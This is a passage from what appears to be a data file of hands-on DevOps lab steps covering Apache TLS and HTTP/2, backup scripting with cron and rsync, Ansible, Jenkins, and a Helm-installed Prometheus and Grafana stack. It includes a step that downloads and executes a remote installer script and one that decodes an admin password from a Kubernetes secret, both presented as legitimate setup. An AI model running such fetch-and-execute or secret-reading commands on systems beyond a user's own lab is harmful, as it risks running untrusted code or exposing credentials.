          { text: 'sudo a2enmod ssl', explanation: 'Enables the Apache SSL module (mod_ssl).' },
          { text: 'sudo openssl req -x509 -nodes -days 365 -newkey rsa:2048 -keyout /etc/ssl/private/apache-selfsigned.key -out /etc/ssl/certs/apache-selfsigned.crt -subj "/CN=localhost"', explanation: 'Generates a 2048-bit RSA private key and a self-signed X.509 certificate valid for one year.' },
          { text: 'sudo bash -c \'cat > /etc/apache2/sites-available/cloudlabs-ssl.conf <<EOF\n<VirtualHost *:443>\n    ServerName cloudlabs.local\n    DocumentRoot /var/www/html\n    SSLEngine on\n    SSLCertificateFile /etc/ssl/certs/apache-selfsigned.crt\n    SSLCertificateKeyFile /etc/ssl/private/apache-selfsigned.key\n</VirtualHost>\nEOF\'', explanation: 'Creates an HTTPS VirtualHost that references the generated certificate and key — this is the step that actually enables HTTPS.' },
          { text: 'sudo a2ensite cloudlabs-ssl.conf', explanation: 'Enable the SSL virtual host so Apache will start serving it.' },
          { text: 'sudo systemctl reload apache2', explanation: 'Reload Apache so it starts serving HTTPS on port 443.' }
        ],
        checkCommand: 'curl -sk https://localhost | grep -o "Welcome to Cloud Labs"',
        expectedOutput: 'Welcome to Cloud Labs'
      },
      {
        id: 'step-6',
        title: 'Log Analysis with Tail',
        instruction: 'Examine the Apache access logs to review recent HTTP requests and diagnose issues.',
        summary: 'Monitor server logs.',
        whyNeeded: 'Log monitoring is essential for debugging and security auditing. Reviewing access entries helps identify malicious patterns or performance bottlenecks.',
        pillarConnection: 'Operational Excellence — log visibility enables faster incident response.',
        commands: [
          {
            text: 'sudo tail -n 20 /var/log/apache2/access.log',
            explanation: 'Prints the last 20 lines of the Apache access log and returns immediately — safe to run in any terminal without blocking.'
          }
        ],
        checkCommand: 'ls /var/log/apache2/access.log',
        expectedOutput: 'access.log'
      },
      {
        id: 'step-7',
        title: 'Final Security Audit',
        instruction: 'Run a security scan on the open ports to ensure only authorized services are reachable.',
        summary: 'Audit system exposure.',
        whyNeeded: 'A final audit verifies that the security rules you applied are actually working as intended before the server goes into full production.',
        pillarConnection: 'Security — regular auditing is key to maintaining a zero-trust architecture.',
        commands: [
          {
            text: 'ss -tulpn | grep LISTEN',
            explanation: 'Lists all programs currently listening on network ports.'
          }
        ],
        checkCommand: 'sudo ss -tulpn | grep apache2',
        expectedOutput: 'apache2'
      },
      {
        id: 'step-8',
        title: 'HTTP/2 Performance Optimization',
        instruction: 'Switch Apache to the event MPM (required for HTTP/2), enable mod_http2, and declare the Protocols directive in the SSL VHost.',
        summary: 'Optimize for modern web performance.',
        whyNeeded: 'HTTP/2 allows multiplexing of requests over a single TCP connection. Apache\'s default mpm_prefork does NOT support HTTP/2 — you must switch to mpm_event first, otherwise the protocol silently falls back to HTTP/1.1.',
        pillarConnection: 'Performance Efficiency — utilizing modern network protocols ensures the lowest possible latency for global users.',
        commands: [
          {
            text: 'sudo a2dismod mpm_prefork',
            explanation: 'Disable the default prefork MPM. HTTP/2 does not work with prefork, so we must turn it off first.'
          },
          {
            text: 'sudo a2enmod mpm_event',
            explanation: 'Enable the event MPM. This is the modern worker model that supports HTTP/2 multiplexing.'
          },
          {
            text: 'sudo a2enmod http2',
            explanation: 'Enables mod_http2 now that a compatible MPM is active.'
          },
          {
            text: 'sudo sed -i "/SSLCertificateKeyFile/a \\    Protocols h2 http\\/1.1" /etc/apache2/sites-available/cloudlabs-ssl.conf',
            explanation: 'Adds the Protocols directive to the cloudlabs SSL VHost (the one created in step 5) to advertise HTTP/2 preference.'
          },
          {
            text: 'sudo systemctl restart apache2',
            explanation: 'Restarts Apache to apply the new MPM and HTTP/2 module changes.'
          }
        ],
        checkCommand: 'curl -sI -k --http2 https://localhost',
        expectedOutput: 'HTTP/2 200'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '4',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Script Initialization',
        instruction: 'Create a new shell script file and add the required shebang line.',
        summary: 'Initialize the backup automation script.',
        whyNeeded: 'Automated backups are critical for disaster recovery. Starting with a proper shell script structure ensures the system knows which interpreter to use (Bash).',
        pillarConnection: 'Reliability — automated, consistent backups are a fundamental requirement for the backup and restore strategy.',
        commands: [
          {
            text: 'echo "#!/bin/bash" > backup.sh',
            explanation: 'Creates the script file and adds the shebang line to specify the Bash interpreter.'
          }
        ],
        checkCommand: 'head -n 1 backup.sh',
        expectedOutput: '#!/bin/bash'
      },
      {
        id: 'step-2',
        title: 'Permission Management',
        instruction: 'Grant execute permissions to the script so it can be run as a standalone program.',
        summary: 'Make the script executable.',
        whyNeeded: 'Linux systems require explicit execution bits for security. Without this, the script remains a plain text file that cannot be executed by the system scheduler.',
        pillarConnection: 'Security — managing specific file permissions follows the principle of providing only the necessary rights for operation.',
        commands: [
          {
            text: 'chmod +x backup.sh',
            explanation: 'Modified the file mode to add the executable bit for the current user.'
          }
        ],
        checkCommand: 'ls -l backup.sh',
        expectedOutput: '-rwxr'
      },
      {
        id: 'step-3',
        title: 'Implement Backup Logic',
        instruction: 'Add commands to archive the /etc configuration directory into a compressed tarball.',
        summary: 'Add archiving logic to the script.',
        whyNeeded: 'Compression reduces storage costs and transfer times. Archiving ensures all related configuration files are kept together in a single point-in-time snapshot.',
        pillarConnection: 'Cost Optimization — using compression (gzip) reduces the storage footprint of automated backups.',
        commands: [
          {
            text: 'echo \'tar -czf backup_$(date +%F).tar.gz /etc\' >> backup.sh',
            explanation: 'Appends a tar command that creates a compressed archive with a dynamic date-based filename.'
          }
        ],
        checkCommand: 'grep "tar" backup.sh',
        expectedOutput: 'tar -czf'
      },
      {
        id: 'step-4',
        title: 'Automated Scheduling with Cron',
        instruction: 'Schedule the backup script to run every day at midnight using the system crontab.',
        summary: 'Schedule the script via Crontab.',
        whyNeeded: 'Manual backups are prone to human error and forgetfulness. Automating them via Cron ensures that the task happens reliably without human intervention.',
        pillarConnection: 'Reliability — consistent, scheduled processes are the hallmark of robust operational infrastructure.',
        commands: [
          {
            text: '(crontab -l 2>/dev/null; echo "0 0 * * * $(pwd)/backup.sh") | crontab -',
            explanation: 'Appends a new line to the users crontab to execute the script at 00:00 every day.'
          }
        ],
        checkCommand: 'crontab -l',
        expectedOutput: 'backup.sh'
      },
      {
        id: 'step-5',
        title: 'Log Rotation Setup',
        instruction: 'Configure logrotate for your custom application logs to prevent disk space exhaustion.',
        summary: 'Set up log management.',
        whyNeeded: 'Application logs can grow indefinitely. Log rotation ensures that old logs are compressed and eventually deleted, keeping disk usage stable.',
        pillarConnection: 'Cost Optimization — preventing resource exhaustion reduces emergency maintenance overhead.',
        commands: [
          { text: 'sudo bash -c \'cat > /etc/logrotate.d/myapp <<EOF\n/var/log/myapp/*.log {\n    daily\n    rotate 7\n    compress\n    delaycompress\n    missingok\n    notifempty\n}\nEOF\'', explanation: 'Writes a properly formatted multi-line logrotate config. daily rotates once per day; rotate 7 keeps one week of history; compress gzips old logs; delaycompress skips compressing the most recent rotated file so the app can still write to it; missingok silently skips if the log path does not exist yet; notifempty skips rotation when the log file is empty.' }
        ],
        checkCommand: 'ls /etc/logrotate.d/myapp',
        expectedOutput: 'myapp'
      },
      {
        id: 'step-6',
        title: 'Modular Script Refactoring',
        instruction: 'Refactor your backup script to use functions, making it more readable and maintainable.',
        summary: 'Implement shell script functions.',
        whyNeeded: 'As scripts grow in complexity, linear execution becomes hard to debug. Functions allow you to isolate logic and reuse components across the script.',
        pillarConnection: 'Operational Excellence — clean, modular code is easier to maintain and troubleshoot during service incidents.',
        commands: [
          {
            text: 'cat <<\'EOF\' > backup.sh\n#!/bin/bash\nlog_message() { echo "[$(date)] $1"; }\ncreate_backup() {\n  log_message "Starting backup..."\n  tar -czf backup_$(date +%F).tar.gz /etc\n  log_message "Backup completed."\n}\ncreate_backup\nEOF',
            explanation: 'Rewrites the script using a modular approach with logging and backup functions.'
          }
        ],
        checkCommand: 'grep "log_message" backup.sh',
        expectedOutput: 'log_message'
      },
      {
        id: 'step-7',
        title: 'Remote Disaster Recovery Sync',
        instruction: 'Incorporate rsync logic to mirror your backups to a secondary storage location.',
        summary: 'Implement off-site backup synchronization.',
        whyNeeded: 'Local backups alone are a "single point of failure". If the server hardware fails, you lose both the data and the backup. Remote syncing ensures data survival.',
        pillarConnection: 'Reliability — off-site data replication is a critical component of a robust Disaster Recovery (DR) plan.',
        commands: [
          {
            text: 'echo \'if rsync -avz /var/backups/app/*.tar.gz backup-server:/vault/; then echo "Remote sync OK"; else echo "Remote sync FAILED" >&2; fi\' >> backup.sh',
            explanation: 'Appends a conditional rsync that mirrors compressed archives to a remote vault. Wrapping in if/else means a failed sync is reported to stderr without masking the backup exit code — the script can still complete its local backup even when the remote is unreachable.'
          }
        ],
        checkCommand: 'grep "rsync" backup.sh',
        expectedOutput: 'rsync'
      },
      {
        id: 'step-8',
        title: 'Success Notification Webhooks',
        instruction: 'Add a CURL notification that alerts your monitoring system when a backup cycle completes successfully.',
        summary: 'Add success heartbeat notifications.',
        whyNeeded: 'Silent failures are dangerous. A positive confirmation (heartbeat) ensures that your backup system is healthy and active.',
        pillarConnection: 'Operational Excellence — measuring the health of automated processes via external monitoring integrations.',
        commands: [
          {
            text: 'echo \'curl -s -X POST -d "status=success&host=$(hostname)" https://monitor.internal/webhook\' >> backup.sh',
            explanation: 'Appends a curl heartbeat POST to an internal monitoring endpoint using HTTPS. The $(hostname) variable identifies which server sent the backup so alerts are actionable. In production, replace the URL with a real Dead Man\'s Snitch, Healthchecks.io, or Slack webhook URL stored in an environment variable.'
          }
        ],
        checkCommand: 'grep "curl" backup.sh',
        expectedOutput: 'curl'
      },
      {
        id: 'step-9',
        title: 'Restoration Verification',
        instruction: 'Develop a secondary script that automatically verifies the integrity of the latest backup file.',
        summary: 'Automate backup integrity checks.',
        whyNeeded: 'A backup is only as good as its last successful restore. Regularly testing the integrity of archives prevents the surprise of "corrupt backups" during a real crisis.',
        pillarConnection: 'Reliability — automated testing of recovery procedures ensures that the recovery time objective (RTO) can be met.',
        commands: [
        { text: 'cat <<\'EOF\' > verify.sh\n#!/bin/bash\nLATEST=$(ls -t *.tar.gz 2>/dev/null | head -1)\nif [ -z "$LATEST" ]; then\n  echo "ERROR: No backup archive found."', explanation: 'Creates a proper verification script with a shebang, error handling for missing archives, and a meaningful exit code. tar -tzf lists the archive table of contents without extracting — if the archive is corrupt or truncated, tar exits non-zero and the ERROR branch fires. The exit 1 propagates failure to any calling cron job or CI system. (Part 1)' },
        { text: 'exit 1\nfi\nif tar -tzf "$LATEST" > /dev/null 2>&1; then\n  echo "Integrity OK: $LATEST is valid."\nelse\n  echo "ERROR: $LATEST is corrupt!"', explanation: 'Creates a proper verification script with a shebang, error handling for missing archives, and a meaningful exit code. tar -tzf lists the archive table of contents without extracting — if the archive is corrupt or truncated, tar exits non-zero and the ERROR branch fires. The exit 1 propagates failure to any calling cron job or CI system. (Part 2)' },
        { text: 'exit 1\nfi\nEOF', explanation: 'Creates a proper verification script with a shebang, error handling for missing archives, and a meaningful exit code. tar -tzf lists the archive table of contents without extracting — if the archive is corrupt or truncated, tar exits non-zero and the ERROR branch fires. The exit 1 propagates failure to any calling cron job or CI system. (Part 3)' },
        {
                    text: 'chmod +x verify.sh',
                    explanation: 'Makes the verification utility executable.'
                  }
        ],
        checkCommand: 'ls verify.sh',
        expectedOutput: 'verify.sh'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '84',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Install Configuration Engine',
        instruction: 'Install Ansible on the control node to begin managing infrastructure state.',
        summary: 'Install the Ansible automation platform.',
        whyNeeded: 'Ansible allows for idempotent infrastructure management. Installation on the control node is required to orchestrate tasks across multiple remote servers.',
        pillarConnection: 'Operational Excellence — using configuration management tools like Ansible ensures environment consistency and reduces configuration drift.',
        commands: [
          {
            text: 'sudo apt update',
            explanation: 'Refresh the list of available packages so apt sees the latest Ansible version.'
          },
          {
            text: 'sudo apt install ansible -y',
            explanation: 'Install Ansible. The -y flag auto-answers yes to the confirmation prompt.'
          }
        ],
        checkCommand: 'ansible --version',
        expectedOutput: 'ansible'
      },
      {
        id: 'step-2',
        title: 'Inventory Configuration',
        instruction: 'Define the target hosts in a local inventory file.',
        summary: 'Create an Ansible inventory file.',
        whyNeeded: 'Ansible needs to know which servers to manage. An inventory file organizes your infrastructure into logical groups (e.g., webservers, databases).',
        pillarConnection: 'Operational Excellence — standardized inventory management facilitates clear organizational structure of cloud resources.',
        commands: [
          {
            text: 'printf "[webservers]\\nlocalhost ansible_connection=local\\n" > inventory.ini',
            explanation: 'Creates a two-line inventory file using printf, which correctly expands \\n into actual newlines. Using echo without -e would write the literal string \\n instead of a line break, making the inventory malformed.'
          }
        ],
        checkCommand: 'ls inventory.ini',
        expectedOutput: 'inventory.ini'
      },
      {
        id: 'step-3',
        title: 'Orchestrate Configuration',
        instruction: 'Execute a playbook to ensure the target webservers are configured correctly.',
        summary: 'Run a configuration playbook.',
        whyNeeded: 'Playbooks are the heart of Ansible. They allow you to describe the desired state of your system in a human-readable YAML format.',
        pillarConnection: 'Reliability — idempotent playbooks ensure that re-running configuration tasks always results in the same, predictable state.',
        commands: [
          {
            text: 'cat <<\'EOF\' > main.yml\n---\n- name: Configure webservers\n  hosts: webservers\n  tasks:\n    - name: Create managed config marker\n      copy:\n        content: "managed_by: ansible\\nenv: lab\\n"\n        dest: /tmp/ansible-managed.conf\n    - name: Verify config exists\n      stat:\n        path: /tmp/ansible-managed.conf\n      register: result\n    - name: Report status\n      debug:\n        msg: "Config present: {{ result.stat.exists }}"\nEOF',
            explanation: 'Creates the playbook file. Tasks use the copy and stat modules which do not require sudo — so no password prompt on a real machine. The managed config file at /tmp is writable by any user.'
          },
          {
            text: 'ansible-playbook -i inventory.ini main.yml',
            explanation: 'Runs the playbook. With ansible_connection=local, Ansible manages the machine directly without SSH. No sudo required for this lab\'s tasks.'
          }
        ],
        checkCommand: 'grep "hosts: webservers" main.yml',
        expectedOutput: 'hosts: webservers'
      },
      {
        id: 'step-4',
        title: 'Variables & Templates',
        instruction: 'Modularize your configuration using variables and Jinja2 templates for dynamic content.',
        summary: 'Implement Ansible Variables.',
        whyNeeded: 'Hardcoding values makes automation brittle. Templates allow you to inject environment-specific data (like server IPs or port numbers) into config files at runtime.',
        pillarConnection: 'Operational Excellence — template-driven configuration management reduces duplication and simplifies environment scaling.',
        commands: [
          {
            text: 'echo "server_name: CloudLabs-Demo" > vars.yml',
            explanation: 'Creates a variable file to store configuration parameters.'
          }
        ],
        checkCommand: 'ls vars.yml',
        expectedOutput: 'vars.yml'
      },
      {
        id: 'step-5',
        title: 'Ansible Loops & Conditionals',
        instruction: 'Implement loops to manage multiple resources efficiently and conditionals to handle environment-specific logic.',
        summary: 'Add complex logic to playbooks.',
        whyNeeded: 'Real-world infrastructure isn\'t static. Loops allow you to install multiple packages in one task, and conditionals ensure scripts only run on the correct operating systems.',
        pillarConnection: 'Performance Efficiency — vectorized tasks in Ansible reduce the overhead of multiple SSH connections for similar operations.',
        commands: [
          {
            text: 'cat <<EOF >> main.yml\n- name: Install multiple packages\n  apt:\n    name: "{{ item }}"\n    state: present\n  loop:\n    - git\n    - vim\n    - curl\nEOF',
            explanation: 'Appends a looped task to the playbook for bulk package management.'
          }
        ],
        checkCommand: 'grep "loop:" main.yml',
        expectedOutput: 'loop:'
      },
      {
        id: 'step-6',
        title: 'Ansible Galaxy Roles',
        instruction: 'Initialize a new Ansible Role to organize your automation into reusable and shareable components.',
        summary: 'Modularize configuration with Roles.',
        whyNeeded: 'Single-file playbooks become unmanageable at scale. Roles provide a standardized directory structure for separating tasks, handlers, variables, and templates.',
        pillarConnection: 'Operational Excellence — using the Galaxy standard for Roles ensures that your automation is portable and follows community best practices.',
        commands: [
          {
            text: 'ansible-galaxy role init common_config',
            explanation: 'Generates the full scaffold directory for a production-grade Ansible role.'
          }
        ],
        checkCommand: 'ls common_config/tasks/main.yml',
        expectedOutput: 'main.yml'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '83',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Launch the Jenkins Controller',
        instruction: 'Jenkins is provisioned and waiting. Click "Start using Jenkins" in the panel on the right to bring the controller online and create the first pipeline job.',
        summary: 'Boot the automation server.',
        whyNeeded: 'Jenkins is the central hub for CI/CD. Starting the controller provisions the pipeline execution engine that coordinates builds, tests, and deployments across every environment.',
        pillarConnection: 'Operational Excellence — centralised automation is the foundation of high deployment frequency.',
        commands: [],
        checkCommand: 'jenkins_start',
        expectedOutput: 'started'
      },
      {
        id: 'step-2',
        title: 'Author the Jenkinsfile',
        instruction: 'The pipeline editor on the right contains a declarative Jenkinsfile. Make sure it has Build, Test, and Deploy stages, then click Save. Once saved, click Build Now to trigger the first run.',
        summary: 'Version-control the pipeline definition.',
        whyNeeded: 'Pipeline-as-Code stores build logic alongside application source. Every change is peer-reviewed and reproducible — no more manually clicking boxes in a UI that nobody can audit.',
        pillarConnection: 'Operational Excellence — a Jenkinsfile makes the build process as auditable as the application code itself.',
        commands: [],
        checkCommand: 'jenkins_pipeline',
        expectedOutput: 'saved'
      },
      {
        id: 'step-3',
        title: 'Store a Credential',
        instruction: 'Use the Credentials panel on the right. Select a Kind, enter a meaningful ID (e.g. sap-api-key or deploy-token), then click Create to encrypt and store the secret.',
        summary: 'Encrypt secrets in the Jenkins credential store.',
        whyNeeded: 'Hardcoding tokens in a Jenkinsfile is a critical security failure. The Jenkins credentials store encrypts secrets at rest so pipelines reference them safely by ID — the secret value never appears in logs.',
        pillarConnection: 'Security — centralised secret management keeps credentials out of source control and build logs.',
        commands: [],
        checkCommand: 'jenkins_credential',
        expectedOutput: 'stored'
      },
      {
        id: 'step-4',
        title: 'Register a Build Agent',
        instruction: 'Open the Nodes panel on the right. Give the agent a name (e.g. build-agent-01) and click Create Agent to register it with the controller.',
        summary: 'Offload builds to a dedicated executor.',
        whyNeeded: 'Running builds on the controller wastes resources and is a security risk. Build agents isolate workloads and provide horizontal scale — when jobs queue, you add more agents without touching the controller.',
        pillarConnection: 'Reliability — distributed builds keep the controller responsive and stable under peak load.',
        commands: [],
        checkCommand: 'jenkins_agent',
        expectedOutput: 'connected'
      },
      {
        id: 'step-5',
        title: 'Archive Build Artifacts',
        instruction: 'Click "Apply archiveArtifacts" in the panel on the right. This adds a post-build step that fingerprints and stores build outputs with every run — a new build triggers automatically.',
        summary: 'Preserve binaries for traceability and rollback.',
        whyNeeded: 'Artifacts create a 1:1 record between a commit and what was shipped. fingerprint: true links artifacts across jobs so Jenkins can tell you exactly which build produced the file in production.',
        pillarConnection: 'Reliability — formal artifact management provides a clear audit trail from code commit to deployed binary.',
        commands: [],
        checkCommand: 'jenkins_archive',
        expectedOutput: 'archived'
      },
      {
        id: 'step-6',
        title: 'Optimise with Parallel Stages',
        instruction: 'Click "Convert to parallel" in the panel on the right. Lint and Test will run simultaneously in the Stage View, cutting total feedback time in half.',
        summary: 'Run independent stages concurrently.',
        whyNeeded: 'Linear pipelines are slow by design. Lint and Unit Tests are fully independent — parallelising them halves the feedback cycle for every developer push without adding infrastructure.',
        pillarConnection: 'Performance Efficiency — parallel execution is the highest-leverage way to cut developer wait time.',
        commands: [],
        checkCommand: 'jenkins_parallel',
        expectedOutput: 'parallel'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '2',
    environment: 'kubernetes',
    steps: [
      {
        id: 'step-1',
        title: 'Artifact Manager Installation',
        instruction: 'Verify your kubectl context is pointing at the correct cluster, then install Helm using the architecture-aware official script.',
        summary: 'Verify cluster context and install Helm.',
        whyNeeded: 'Helm is the industry-standard package manager for Kubernetes. Before installing anything, confirming the kubectl context prevents accidentally deploying into the wrong cluster — a common and costly mistake.',
        pillarConnection: 'Operational Excellence — using standardized package managers ensures repeatable and predictable deployments across all environments.',
        commands: [
        { text: 'kubectl config current-context', explanation: 'Confirms which cluster kubectl is currently targeting. If this shows the wrong cluster, run "kubectl config use-context <name>" before continuing — every subsequent command will run against whatever cluster is shown here. (Part 1)' },
        { text: 'kubectl cluster-info', explanation: 'Confirms which cluster kubectl is currently targeting. If this shows the wrong cluster, run "kubectl config use-context <name>" before continuing — every subsequent command will run against whatever cluster is shown here. (Part 2)' },
        { text: 'curl -fsSL -o get_helm.sh https://raw.githubusercontent.com/helm/helm/main/scripts/get-helm-3', explanation: 'Downloads and runs the official Helm installer. The script auto-detects your OS and CPU architecture (amd64 or arm64), so it installs the correct binary on both Intel and Apple Silicon / ARM Linux machines. (Part 1)' },
        { text: 'chmod 700 get_helm.sh', explanation: 'Downloads and runs the official Helm installer. The script auto-detects your OS and CPU architecture (amd64 or arm64), so it installs the correct binary on both Intel and Apple Silicon / ARM Linux machines. (Part 2)' },
        { text: './get_helm.sh', explanation: 'Downloads and runs the official Helm installer. The script auto-detects your OS and CPU architecture (amd64 or arm64), so it installs the correct binary on both Intel and Apple Silicon / ARM Linux machines. (Part 3)' }
        ],
        checkCommand: 'helm version',
        expectedOutput: 'version.BuildInfo'
      },
      {
        id: 'step-2',
        title: 'Observability Stack Preparation',
        instruction: 'Add the Prometheus community repository and update your local chart index.',
        summary: 'Prepare the monitoring chart repository.',
        whyNeeded: 'Keeping repository indices up-to-date ensures that you are deploying the latest security patches and feature updates for your monitoring components.',
        pillarConnection: 'Reliability — using the latest stable versions of monitoring tools ensures you have access to the most robust data collection mechanisms.',
        commands: [
          {
            text: 'helm repo add prometheus-community https://prometheus-community.github.io/helm-charts',
            explanation: 'Registers the official community-maintained repository for Prometheus and Grafana charts.'
          },
          {
            text: 'helm repo update',
            explanation: 'Synchronizes your local cache with the remote repository to fetch the latest metadata.'
          }
        ],
        checkCommand: 'helm repo list',
        expectedOutput: 'prometheus-community'
      },
      {
        id: 'step-3',
        title: 'Full-Stack Monitoring Deployment',
        instruction: 'Deploy the kube-prometheus-stack into a dedicated namespace. On local clusters (Docker Desktop, minikube, kind) one extra flag is required.',
        summary: 'Provision the Prometheus and Grafana stack.',
        whyNeeded: 'A full-stack monitoring solution provides end-to-end visibility, from low-level node metrics to high-level application dashboards and alerting rules.',
        pillarConnection: 'Operational Excellence — comprehensive monitoring is the foundation of the "Measure" phase in the DevOps lifecycle.',
        commands: [
          {
            text: 'kubectl create namespace monitoring',
            explanation: 'Creates a logical boundary to isolate monitoring resources from application workloads.'
          },
          {
            text: 'helm install monitoring prometheus-community/kube-prometheus-stack --namespace monitoring --set prometheus-node-exporter.hostRootFsMount.enabled=false --wait',
            explanation: 'Deploys Prometheus, Grafana, and Alertmanager. The hostRootFsMount flag is required on local clusters (Docker Desktop, minikube, kind) where the node-exporter cannot mount the host root filesystem — without it the DaemonSet stays in CrashLoopBackOff. Works on amd64 and arm64. --wait blocks until all pods are Ready so the check command below is meaningful.'
          }
        ],
        checkCommand: 'helm status monitoring -n monitoring',
        expectedOutput: 'deployed'
      },
      {
        id: 'step-4',
        title: 'Customizing Dashboards',
        instruction: 'Expose the Grafana service and log in to explore the pre-built Kubernetes dashboards.',
        summary: 'Expose and access the Grafana dashboard.',
        whyNeeded: 'Raw metrics are hard to interpret. Dashboards provide visual maps of cluster health, helping you spot trends and anomalies quickly.',
        pillarConnection: 'Operational Excellence — visual observability allows for faster incident response and better capacity planning.',
        commands: [
        {
                    text: 'kubectl get svc -n monitoring | grep grafana',
                    explanation: 'Locates the Grafana service name deployed by the Helm chart.'
                  },
        {
                    text: 'kubectl port-forward -n monitoring svc/monitoring-grafana 3000:80 &',
                    explanation: 'Runs a port-forward in the background to map localhost:3000 to the Grafana service. Access the UI at http://localhost:3000.'
                  },
        { text: 'kubectl get secret -n monitoring monitoring-grafana -o jsonpath="{.data.admin-password}" | base64 --decode', explanation: 'Retrieves the auto-generated Grafana admin password from the Kubernetes secret. The default username is "admin". (Part 1)' },
        { text: 'echo', explanation: 'Retrieves the auto-generated Grafana admin password from the Kubernetes secret. The default username is "admin". (Part 2)' }
        ],
        checkCommand: 'kubectl get svc -n monitoring',
        expectedOutput: 'monitoring-grafana'
      },
      {
        id: 'step-5',
        title: 'Application Service Monitoring',
        instruction: 'Define a ServiceMonitor resource to tell Prometheus to start scraping metrics from your custom application.',
        summary: 'Implement custom metric scraping.',
        whyNeeded: 'Prometheus doesn\'t automatically know about your app. ServiceMonitors are the Kubernetes-native way to configure target discovery in a dynamic environment.',
        pillarConnection: 'Reliability — automated discovery of new application instances ensures monitoring coverage scales with your application.',
        commands: [
          {
            text: 'cat <<EOF > service-monitor.yaml\napiVersion: monitoring.coreos.com/v1\nkind: ServiceMonitor\nmetadata:\n  name: app-monitor\n  namespace: monitoring\n  labels:\n    release: monitoring\nspec:\n  selector:\n    matchLabels:\n      app: web-server\n  endpoints:\n  - port: web\nEOF\nkubectl apply -f service-monitor.yaml',
            explanation: 'Creates a Prometheus Operator resource that identifies any service labeled "web-server" as a metrics source.'
          }
        ],
        checkCommand: 'kubectl get servicemonitor -n monitoring',
        expectedOutput: 'app-monitor'
      },
      {
        id: 'step-6',
        title: 'AlertManager & Slack Integration',
        instruction: 'Configure AlertManager to send high-priority notifications to a Slack channel when high memory usage is detected.',
        summary: 'Implement automated paging/alerting.',
        whyNeeded: 'Passive monitoring is useless if nobody sees the errors. Alerting closes the loop between "knowing there is a problem" and "fixing the problem".',
        pillarConnection: 'Operational Excellence — proactive alerting reduces the Mean Time to Repair (MTTR) by notifying the on-call team instantly.',
        commands: [
          {
            text: 'cat <<EOF > alertmanager-config.yaml\nalertmanager:\n  config:\n    global:\n      slack_api_url: "https://hooks.slack.com/services/T0000/B0000/XXXX"\n    route:\n      receiver: "slack-notifications"\n      group_by: [alertname, namespace]\n      group_wait: 30s\n      group_interval: 5m\n      repeat_interval: 12h\n    receivers:\n    - name: "slack-notifications"\n      slack_configs:\n      - channel: "#alerts"\n        send_resolved: true\nEOF\nhelm upgrade monitoring prometheus-community/kube-prometheus-stack --namespace monitoring -f alertmanager-config.yaml --set prometheus-node-exporter.hostRootFsMount.enabled=false',
